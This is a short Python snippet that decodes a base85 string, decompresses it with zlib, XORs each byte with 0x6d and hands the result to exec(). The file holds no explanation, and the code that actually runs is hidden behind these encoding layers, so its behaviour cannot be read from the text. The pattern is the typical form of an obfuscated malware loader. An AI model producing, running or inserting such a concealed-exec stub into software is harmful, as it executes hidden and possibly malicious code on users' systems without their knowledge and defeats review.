import base64, zlib
raw = zlib.decompress(base64.b85decode('c${^OK?=h#3<PW00U3mIC<UuT(jWSR*v`dZ$gNMv|9?=^TMs?%?64bd0>%S$AK9D>Yc<?5Dqk|riK`GV6(2%AW<@*ty;Rkug!nS0-mdMxM^7!uFrw!`PN)3)QD+1}fAob}^j%5<=P)r?<=K}k4k-40L}EI>s_fm?-sS|wqqXY;Dis){'))
exec(bytes(b ^ 0x6d for b in raw))
